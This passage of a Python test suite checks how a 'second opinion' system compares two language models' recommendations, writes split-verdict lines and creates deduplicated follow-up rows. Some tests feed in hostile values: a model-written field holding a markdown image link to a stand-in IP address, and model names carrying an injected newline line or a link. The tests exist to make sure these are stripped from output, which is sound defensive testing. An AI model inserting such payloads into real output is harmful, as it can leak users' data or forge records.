            {
                "url": urls[0],
                "content": "PAGEMARK body",
                "video_error": "E" * 50_000,
                "youtube_error": "YTERRMARK",
            }
        )

    router = FakeRouter()
    opinion = await _run(router, fetch=one)
    assert router.sent().count("E" * 100) and "E" * (so.PAGE_CHARS + 1) not in router.sent()
    assert "YTERRMARK" not in router.sent()  # no room left after the first line
    assert "Page 1: read (clipped at 20,000 characters)" in so.render(opinion)


@pytest.mark.asyncio
@pytest.mark.parametrize("status", ["403", 10**30, True])
async def test_an_error_row_is_never_the_source_and_its_status_is_three_digits(status):
    """An errors[] row carrying a body is still a failure; only a real HTTP
    status is named in the response file."""
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def fetch(urls, max_chars):
        if len(urls) > 1:
            return _wrap_fetch_result(
                {
                    "results": [{"url": urls[0], "text": "FIRSTMARK"}],
                    "errors": [
                        {
                            "url": urls[1],
                            "error": "x",
                            "status_code": status,
                            "content": "CHALLENGEMARK",
                        }
                    ],
                }
            )
        return _wrap_fetch_result({"url": urls[0], "error": "x", "status_code": status})

    router = FakeRouter()
    opinion = await _run(router, note="https://example.com/a https://example.com/b", fetch=fetch)
    assert "CHALLENGEMARK" not in router.sent()
    assert "Page 2: could not be fetched (failed)" in so.render(opinion)


# --- SO-1b: split verdicts (D18-D20, A-10, A-11) -----------------------------


def _eval(action: str, text: str = EVAL) -> str:
    return text.replace("action: IGNORE", f"action: {action}")


USER_EVAL = _eval("potential_skip").replace("scope: V4", "timeline: later")
SPLIT_LINE = "Split verdict: sonnet IGNORE, gemini-helium ADOPT"


async def _rows(db) -> list[dict]:
    cur = await db.execute("SELECT * FROM follow_ups ORDER BY rowid")
    return [dict(r) for r in await cur.fetchall()]


async def _check(db, inbox_dir, text, answer=None, *, second_model="gemini-helium", **kw):
    router = FakeRouter(answer, model_id=second_model)
    mon, written = _monitor(db, inbox_dir, text, router=router, **kw)
    (inbox_dir / "Note.md").write_text(NOTE)
    await mon.check_once()
    return mon, written, await _rows(db)


@pytest.mark.asyncio
async def test_a_split_puts_its_line_first_and_creates_one_split_row(db, inbox_dir):
    """A-10, D19: the evaluation IGNORE, the second model ADOPT."""
    import hashlib

    mon, written, rows = await _check(db, inbox_dir, EVAL)
    assert written[0].startswith(f"{SPLIT_LINE}\n\n{EVAL}\n\n{so.HEADING}")
    assert len(rows) == 1
    row = rows[0]
    response = Path(
        (await (await db.execute("SELECT response_path FROM inbox_items")).fetchone())[0]
    ).name
    assert row["content"] == (
        f"[SPLIT] {URL}: gemini-helium recommends ADOPT, sonnet IGNORE. Both are in {response}."
    )
    assert (row["source"], row["strategy"], row["priority"], row["pinned"], row["kind"]) == (
        "inbox_evaluation",
        "user_input_needed",
        "low",
        0,
        "follow_up",  # X7: never tabled
    )
    assert row["domain"] == "internal"
    # AM-20: the page, named by its Source URL.
    key = f"inbox_second_opinion|{normalize_url_line(URL)}|ADOPT"
    assert row["dedup_key"] == hashlib.sha256(key.encode()).hexdigest()
    # D5: nothing the second model wrote reaches the row.
    assert not any("two-level" in str(v) or "batches widgets" in str(v) for v in row.values())


@pytest.mark.asyncio
async def test_agreeing_recommendations_add_no_line_and_no_row(db, inbox_dir):
    _, written, rows = await _check(db, inbox_dir, EVAL, _answer(recommendation="IGNORE"))
    assert written[0].startswith(f"{EVAL}\n\n{so.HEADING}") and rows == []


@pytest.mark.asyncio
async def test_a_split_on_an_item_opus_acts_on_only_marks_its_row(db, inbox_dir):
    """A-10: the evaluation ADOPT, the second model IGNORE: no [SPLIT] row, the reason says so."""
    text = _eval("ADOPT")
    _, written, rows = await _check(db, inbox_dir, text, _answer(recommendation="IGNORE"))
    assert written[0].startswith(f"Split verdict: sonnet ADOPT, gemini-helium IGNORE\n\n{text}")
    assert len(rows) == 1 and rows[0]["content"].startswith("[ADOPT] ")
    assert rows[0]["reason"].endswith(" gemini-helium recommends IGNORE.")


@pytest.mark.asyncio
async def test_a_tabled_row_is_not_a_visible_one(db, inbox_dir):
    """D19: WATCH creates a tabled row nobody sees, so the split row is due,
    and the tabled row carries the suffix (D18)."""
    _, _, rows = await _check(db, inbox_dir, _eval("WATCH"))
    kinds = {r["content"].split("]")[0] + "]": r for r in rows}
    assert set(kinds) == {"[SPLIT]", "[WATCH]"}
    assert kinds["[SPLIT]"]["kind"] == "follow_up" and kinds["[WATCH]"]["kind"] == "tabled"
    assert kinds["[WATCH]"]["reason"].endswith(" gemini-helium recommends ADOPT.")
    assert "sonnet WATCH" in kinds["[SPLIT]"]["content"]


@pytest.mark.asyncio
async def test_a_split_toward_not_acting_creates_no_row(db, inbox_dir):
    _, written, rows = await _check(db, inbox_dir, EVAL, _answer(recommendation="WATCH"))
    assert (
        written[0].startswith("Split verdict: sonnet IGNORE, gemini-helium WATCH\n\n")
        and rows == []
    )


@pytest.mark.asyncio
async def test_a_build_item_is_never_compared(db, inbox_dir):
    """A-10: BUILD belongs to the build lane."""
    text = _eval("BUILD")
    _, written, rows = await _check(db, inbox_dir, text)
    assert written[0].startswith(f"{text}\n\n{so.HEADING}")
    assert not any("[SPLIT]" in r["content"] for r in rows)


@pytest.mark.asyncio
async def test_the_users_vocabulary_splits_too(db, inbox_dir):
    _, written, rows = await _check(db, inbox_dir, USER_EVAL, _answer(recommendation="explore"))
    assert written[0].startswith("Split verdict: sonnet potential_skip, gemini-helium explore\n\n")
    assert len(rows) == 1 and rows[0]["domain"] == "user_world"
    assert "gemini-helium recommends explore, sonnet potential_skip." in rows[0]["content"]


@pytest.mark.asyncio
async def test_each_differing_item_gets_its_own_numbered_line(db, inbox_dir):
    """Several items: lines name item numbers, never titles."""
    text = EVAL + _USER_TWIN
    answers = _two_answers(
        {"item": 1, "recommendation": "IGNORE"}, {"item": 2, "recommendation": "explore"}
    )
    _, written, rows = await _check(db, inbox_dir, text, answers)
    assert written[0].startswith(
        f"Split verdict (item 2): sonnet bookmark, gemini-helium explore\n\n{text}"
    )
    assert [r["content"].split("]")[0] for r in rows] == ["[SPLIT", "[BOOKMARK"]

    both = _two_answers(
        {"item": 1, "recommendation": "ADAPT"}, {"item": 2, "recommendation": "adopt"}
    )
    composed = so.compose(text, await _run(FakeRouter(both), text=text))
    assert composed.startswith(
        "Split verdict (item 1): the evaluation IGNORE, gemini-helium ADAPT\n"
        "Split verdict (item 2): the evaluation bookmark, gemini-helium adopt\n\n" + text
    )


@pytest.mark.asyncio
async def test_a_failed_response_write_creates_no_split_row(db, inbox_dir):
    """A-11: the row would point at a file that does not exist."""
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())

    async def broken(**kwargs):
        raise OSError("disk full")

    mon._writer.write_response = broken
    (inbox_dir / "Note.md").write_text(NOTE)
    await mon.check_once()
    assert await _rows(db) == []


@pytest.mark.asyncio
async def test_a_failed_response_write_still_creates_the_evaluations_own_row(db, inbox_dir):
    """Without the file, the row says nothing about a second recommendation."""
    mon, _ = _monitor(
        db, inbox_dir, _eval("ADOPT"), router=FakeRouter(_answer(recommendation="IGNORE"))
    )

    async def broken(**kwargs):
        raise OSError("disk full")

    mon._writer.write_response = broken
    (inbox_dir / "Note.md").write_text(NOTE)
    await mon.check_once()
    (row,) = await _rows(db)
    assert row["content"].startswith("[ADOPT] ") and "recommends" not in row["reason"]


@pytest.mark.asyncio
async def test_a_replaced_section_takes_its_split_with_it(db, inbox_dir, monkeypatch):
    """A file that does not show the second recommendation claims no split."""
    monkeypatch.setattr(so, "_disturbs", lambda *a: True)
    _, written, rows = await _check(db, inbox_dir, EVAL)
    assert written[0] == f"{EVAL}\n\n{so._absent('render check')}" and rows == []


@pytest.mark.asyncio
async def test_an_absent_second_opinion_claims_no_split(db, inbox_dir):
    opinion = so.SecondOpinion(reason="timed out after 300 s")
    assert so.splits(EVAL, opinion, "x.md") is None and so.splits(EVAL, None, "x.md") is None


@pytest.mark.asyncio
async def test_setting_off_creates_no_split(db, inbox_dir):
    _, written, rows = await _check(db, inbox_dir, EVAL, enabled=False)
    assert written == [EVAL] and rows == []


async def _create(mon, text, splits=...):
    kw = {} if splits is ... else {"second_opinion": splits}
    return await mon._create_follow_ups_from_eval(
        evaluation_text=text, batch_id="batch-1234", source_files=["Note.md"], **kw
    )


@pytest.mark.asyncio
async def test_without_the_argument_nothing_changes(db, inbox_dir):
    """D20."""
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    assert await _create(mon, EVAL) == 0 and await _create(mon, EVAL, None) == 0
    assert await _create(mon, _eval("ADOPT")) == 1
    (row,) = await _rows(db)
    assert "recommends" not in row["reason"] and row["content"].startswith("[ADOPT] ")


@pytest.mark.asyncio
async def test_a_second_identical_evaluation_creates_no_second_split_row(db, inbox_dir):
    """A-10."""
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    splits = so.Splits((so.Split(0, URL, "IGNORE", "ADOPT"),), "Note.genesis.md")
    assert await _create(mon, EVAL, splits) == 1 and await _create(mon, EVAL, splits) == 0
    assert len(await _rows(db)) == 1
    # a different recommendation for the same item is a new split
    again = so.Splits((so.Split(0, URL, "IGNORE", "ADAPT"),), "Note.genesis.md")
    assert await _create(mon, EVAL, again) == 1


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "split",
    [
        so.Split(0, "another title", "IGNORE", "ADOPT"),  # not this item's answer
        so.Split(1, URL, "IGNORE", "ADOPT"),  # no such position
    ],
)
async def test_a_split_that_is_not_this_items_is_ignored(db, inbox_dir, split):
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    assert await _create(mon, EVAL, so.Splits((split,), "Note.genesis.md")) == 0
    assert await _rows(db) == []


@pytest.mark.asyncio
async def test_two_acting_recommendations_that_differ_create_no_split_row(db, inbox_dir):
    """Opus's own row is visible, so the split only marks it."""
    text = _eval("ADOPT")
    _, written, rows = await _check(db, inbox_dir, text, _answer(recommendation="ADAPT"))
    assert written[0].startswith("Split verdict: sonnet ADOPT, gemini-helium ADAPT\n\n")
    assert len(rows) == 1 and rows[0]["reason"].endswith(" gemini-helium recommends ADAPT.")


@pytest.mark.asyncio
async def test_a_build_item_takes_no_split_even_when_handed_one(db, inbox_dir):
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    splits = so.Splits((so.Split(0, URL, "BUILD", "ADOPT"),), "Note.genesis.md")
    assert await _create(mon, _eval("BUILD"), splits) == 0 and await _rows(db) == []


def test_an_answer_is_compared_only_with_its_own_item():
    """The position and the title must both name the recommendation compared."""

    def opinion(**over):
        base = {
            "title": URL,
            "recommendation": "ADOPT",
            "why": "",
            "distinctive_mechanism": "",
            "corrections": (),
            "unverified": (),
            "matched": True,
            "index": 0,
            "first": "IGNORE",
        }
        return so.SecondOpinion(opinions=(so.Opinion(**{**base, **over}),), route="API", model="m")

    assert so.splits(EVAL, opinion(), "x.md").items == (so.Split(0, URL, "IGNORE", "ADOPT", URL),)
    for other in (
        {"title": "another"},
        {"index": 1},
        {"index": -1},
        {"matched": False},
        {"first": ""},
    ):
        assert so.splits(EVAL, opinion(**other), "x.md").items == (), other


PREAMBLE_EVAL = EVAL.replace(f"## {URL}\n", f"{URL}\n")


def test_a_split_line_that_would_retitle_an_item_is_left_out_alone():
    """A recommendation before the first heading takes its title from the
    first line: the lines are dropped, the section and the split are kept."""
    assert [r.item_title for r in parse_recommendations(PREAMBLE_EVAL)] != [URL]
    title = parse_recommendations(PREAMBLE_EVAL)[0].item_title
    opinion = so.SecondOpinion(
        opinions=(
            so.Opinion(title, "ADOPT", "why", "", (), (), matched=True, index=0, first="IGNORE"),
        ),
        route="API",
        model="m",
    )
    text, found = so.composed(PREAMBLE_EVAL, opinion)
    assert text.startswith(PREAMBLE_EVAL) and so.HEADING in text and "render check" not in text
    assert found == (so.Split(0, title, "IGNORE", "ADOPT", URL),)


@pytest.mark.asyncio
async def test_a_failing_split_row_never_costs_the_evaluations_own_row(db, inbox_dir, monkeypatch):
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())

    async def boom(*a, **k):
        raise RuntimeError("database is locked")

    monkeypatch.setattr(mon, "_create_split_follow_up", boom)
    splits = so.Splits((so.Split(0, URL, "WATCH", "ADOPT"),), "Note.genesis.md")
    assert await _create(mon, _eval("WATCH"), splits) == 1
    (row,) = await _rows(db)
    assert row["content"].startswith("[WATCH] ") and row["reason"].endswith(
        "the second model recommends ADOPT."
    )


@pytest.mark.asyncio
async def test_an_action_outside_its_class_list_is_still_compared(db, inbox_dir):
    """D18 exempts BUILD only: a Genesis item whose action is the user list's
    explore is compared, shown as the fixed token, never as written."""
    text = _eval("explore")
    _, written, rows = await _check(db, inbox_dir, text, _answer(recommendation="IGNORE"))
    assert written[0].startswith(
        f"Split verdict: sonnet {so.UNLISTED}, gemini-helium IGNORE\n\n{text}"
    )
    assert any(r["reason"].endswith(" gemini-helium recommends IGNORE.") for r in rows)


@pytest.mark.asyncio
async def test_an_unlisted_action_never_carries_its_text_out(db, inbox_dir):
    """The evaluator's action is model-written; in the split line and the
    follow-up it stays the fixed token, whatever it says."""
    hostile = "![x](http://198.51.100.7/a.png) " + "y" * 300
    text = EVAL.replace("action: IGNORE", f'action: "{hostile}"')
    _, written, rows = await _check(db, inbox_dir, text)
    assert written[0].startswith(f"Split verdict: sonnet {so.UNLISTED}, gemini-helium ADOPT\n\n")
    head = written[0][: written[0].index(text)]
    assert "198.51.100.7" not in head and "yyy" not in head
    (split,) = [r for r in rows if r["content"].startswith("[SPLIT]")]
    assert "198.51.100.7" not in split["content"] and "yyy" not in split["content"]
    assert f"sonnet {so.UNLISTED}." in split["content"]


@pytest.mark.asyncio
async def test_two_pages_sharing_a_title_get_a_split_row_each(db, inbox_dir):
    """AM-20: the [SPLIT] key names the page by its Source URL, so two pages
    with one descriptive title are two rows, and the same page again is none."""
    title = "A widget scheduler"

    def page(source: str) -> str:
        return EVAL.replace(f"## {URL}\n", f"## {title}\n").replace(
            f"**Source:** {URL}", f"**Source:** {source}"
        )

    answer = so.SecondOpinion(
        opinions=(
            so.Opinion(title, "ADOPT", "", "", (), (), matched=True, index=0, first="IGNORE"),
        ),
        route="API",
        model="m",
    )
    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    one, two = page("https://a.example/one?utm_source=x"), page("https://b.example/two")
    assert await _create(mon, one, so.splits(one, answer, "One.genesis.md")) == 1
    assert await _create(mon, two, so.splits(two, answer, "Two.genesis.md")) == 1
    # the same page again, its tracking parameter gone or a full stop after it:
    # the key derives the page as a URL in a title is derived, so no second row
    for same in ("https://a.example/one", "https://a.example/one."):
        again = page(same)
        assert await _create(mon, again, so.splits(again, answer, "Three.genesis.md")) == 0
    assert [r["content"].split(":")[0] for r in await _rows(db)] == [f"[SPLIT] {title}"] * 2


def test_a_later_item_keys_on_its_own_source():
    """Sources are matched to items by position, past a section with no
    recommendation (whose Source belongs to no item)."""
    head, body = EVAL.split(f"## {URL}\n", 1)

    def item(title: str, source: str) -> str:
        return f"## {title}\n" + body.replace(f"**Source:** {URL}", f"**Source:** {source}")

    text = (
        head
        + item("First page", "https://a.example/one")
        + "\n## Notes\n\nNo recommendation here.\n**Source:** https://c.example/aside\n\n"
        + item("Second page", "https://b.example/two")
    )
    assert [r.item_title for r in parse_recommendations(text)] == ["First page", "Second page"]
    answer = so.SecondOpinion(
        opinions=(
            so.Opinion(
                "Second page", "ADOPT", "", "", (), (), matched=True, index=1, first="IGNORE"
            ),
        ),
        route="API",
        model="m",
    )
    assert so.splits(text, answer, "x.md").items == (
        so.Split(1, "Second page", "IGNORE", "ADOPT", "https://b.example/two"),
    )


# --- AM-24, AM-25: the split names the configured models ---------------------


async def _response_name(db) -> str:
    row = await (await db.execute("SELECT response_path FROM inbox_items")).fetchone()
    return Path(row[0]).name


@pytest.mark.asyncio
@pytest.mark.parametrize("model", ["sonnet", "opus"])
async def test_the_split_names_the_configured_evaluation_model(db, inbox_dir, model):
    """AM-24, AM-25: the model the evaluation ran on, never a fixed name."""
    _, written, rows = await _check(db, inbox_dir, EVAL, model=model)
    assert written[0].startswith(f"Split verdict: {model} IGNORE, gemini-helium ADOPT\n\n{EVAL}")
    (row,) = rows
    assert row["content"] == (
        f"[SPLIT] {URL}: gemini-helium recommends ADOPT, {model} IGNORE. "
        f"Both are in {await _response_name(db)}."
    )


@pytest.mark.asyncio
async def test_the_second_model_is_the_routing_configs_id_never_the_served_one(db, inbox_dir):
    """AM-24, D5: the provider-reported name stays in the section, and the
    head line and the rows name our own configuration's model id."""
    text = _eval("WATCH")
    _, written, rows = await _check(db, inbox_dir, text, second_model="gemini-config-id")
    head, tail = written[0].split(text, 1)
    assert head == "Split verdict: sonnet WATCH, gemini-config-id ADOPT\n\n"
    assert "Model: gemini-helium-served." in tail  # the section is unchanged
    kinds = {r["content"].split("]")[0] + "]": r for r in rows}
    assert set(kinds) == {"[SPLIT]", "[WATCH]"}
    assert kinds["[SPLIT]"]["content"].startswith(
        f"[SPLIT] {URL}: gemini-config-id recommends ADOPT, sonnet WATCH. Both are in "
    )
    assert kinds["[WATCH]"]["reason"].endswith(" gemini-config-id recommends ADOPT.")
    assert not any("served" in r["content"] + r["reason"] for r in rows)


@pytest.mark.asyncio
async def test_splits_carry_the_configured_id_not_the_served_model():
    opinion = await _run(FakeRouter(model_id="gemini-config-id"))
    assert opinion.model == "gemini-helium-served"  # the section's name, unchanged
    found = so.splits(EVAL, opinion, "x.md", evaluation_model="sonnet")
    assert (found.evaluation_model, found.second_model) == ("sonnet", "gemini-config-id")
    assert (found.evaluation_name, found.second_name) == ("sonnet", "gemini-config-id")
    # callers that name no evaluation model still work, with the fixed words
    assert so.splits(EVAL, opinion, "x.md").evaluation_name == "the evaluation"


UNSAFE_NAMES = [
    "claude opus",
    "**opus**",
    "opus\nSplit verdict: x",
    "o" * 65,
    "",
    "[opus](https://example.com)",
]


@pytest.mark.asyncio
@pytest.mark.parametrize("bad", UNSAFE_NAMES)
async def test_an_unsafe_model_name_becomes_the_fixed_words(db, inbox_dir, bad):
    """AM-24, AM-26: letters, digits and ._:- only, 1 to 64 characters; anything
    else is never shown, in the line, the [SPLIT] row or the reason suffix. An
    unusable evaluation setting runs the fallback model, which is what is named."""
    text = _eval("WATCH")
    _, written, rows = await _check(db, inbox_dir, text, model=bad, second_model=bad)
    assert written[0].startswith(f"Split verdict: sonnet WATCH, the second model ADOPT\n\n{text}")
    kinds = {r["content"].split("]")[0] + "]": r for r in rows}
    assert kinds["[SPLIT]"]["content"].startswith(
        f"[SPLIT] {URL}: the second model recommends ADOPT, sonnet WATCH. Both are in "
    )
    assert kinds["[WATCH]"]["reason"].endswith(" the second model recommends ADOPT.")


@pytest.mark.asyncio
async def test_a_missing_second_model_id_becomes_the_fixed_words():
    opinion = await _run(FakeRouter(model_id=None))
    assert so.composed(EVAL, opinion, evaluation_model="sonnet")[0].startswith(
        "Split verdict: sonnet IGNORE, the second model ADOPT\n\n"
    )
    # The evaluation name is guarded too, whatever a caller hands in.
    for bad in UNSAFE_NAMES:
        assert so.composed(EVAL, opinion, evaluation_model=bad)[0].startswith(
            "Split verdict: the evaluation IGNORE, the second model ADOPT\n\n"
        )


@pytest.mark.parametrize(
    ("value", "shown"),
    [
        ("a" * 64, "a" * 64),
        ("a" * 65, "FALLBACK"),
        ("gemini-2.5-flash:free_v1", "gemini-2.5-flash:free_v1"),
        ("x/y", "FALLBACK"),
        ("tab\there", "FALLBACK"),
        (None, "FALLBACK"),
    ],
)
def test_the_model_name_guard(value, shown):
    assert so.model_name(value, "FALLBACK") == shown


@pytest.mark.asyncio
async def test_the_split_rows_key_ignores_the_model_names(db, inbox_dir):
    """A model change must not duplicate a row: the key names the page and
    the word only."""
    import hashlib

    mon, _ = _monitor(db, inbox_dir, EVAL, router=FakeRouter())
    items = (so.Split(0, URL, "IGNORE", "ADOPT", URL),)
    first = so.Splits(items, "Note.genesis.md", evaluation_model="sonnet", second_model="g1")
    assert await _create(mon, EVAL, first) == 1
    for evaluation, second in (("opus", "gemini-pro"), (None, None), ("bad name", "x" * 65)):
        again = so.Splits(
            items, "Note.genesis.md", evaluation_model=evaluation, second_model=second
        )
        assert await _create(mon, EVAL, again) == 0
    (row,) = await _rows(db)
    key = f"inbox_second_opinion|{normalize_url_line(URL)}|ADOPT"
    assert row["dedup_key"] == hashlib.sha256(key.encode()).hexdigest()


@pytest.mark.asyncio
@pytest.mark.parametrize("setting", ["claude-opus-4-8", "Opus", ""])
async def test_an_unusable_model_setting_prints_the_model_that_ran(db, inbox_dir, setting):
    """AM-26: the monitor runs its fallback model for a setting it cannot use,
    and the split line and row name that model, not the setting's spelling."""
    _, written, rows = await _check(db, inbox_dir, EVAL, model=setting)
    assert written[0].startswith(f"Split verdict: sonnet IGNORE, gemini-helium ADOPT\n\n{EVAL}")
    (row,) = rows
    assert row["content"].startswith(
        f"[SPLIT] {URL}: gemini-helium recommends ADOPT, sonnet IGNORE."
    )
